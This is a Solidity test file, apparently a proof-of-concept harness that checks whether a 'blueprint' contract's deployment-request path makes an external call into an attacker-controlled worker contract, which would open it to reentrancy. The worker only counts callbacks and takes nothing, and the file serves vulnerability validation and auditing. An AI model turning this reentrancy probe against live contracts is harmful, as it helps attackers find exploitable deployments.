// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintSubmit_9001_L07b1_r2 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract ReentrantWorker_9001_L07b1_r2 {
    uint256 public callbacks;

    function attack(address blueprint, bytes32 projectId, bytes32 requestID) external {
        IBlueprintSubmit_9001_L07b1_r2(blueprint).submitDeploymentRequest(projectId, requestID);
    }

    fallback() external payable {
        callbacks++;
    }

    receive() external payable {
        callbacks++;
    }
}

contract Exploit_9001_L07b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pid = bytes32(uint256(0x9001));
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "base64Proposal",
            "https://example.com"
        );

        ReentrantWorker_9001_L07b1_r2 worker = new ReentrantWorker_9001_L07b1_r2();
        _attacker(address(worker));
        _victim(address(this));
        _protocol(address(blueprint));

        worker.attack(address(blueprint), pid, requestID);

        // Claimed harm: the acceptance path must invoke attacker code so the
        // fallback/receive hook fires and reentrancy is possible. Assert the
        // harmful outcome so the test FAILS when the vulnerability is absent.
        assertGt(worker.callbacks(), 0, "no reentrancy callback: acceptance path made no external call");

        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, address(worker), "worker was not recorded as deployWorkerAddr");
    }
}

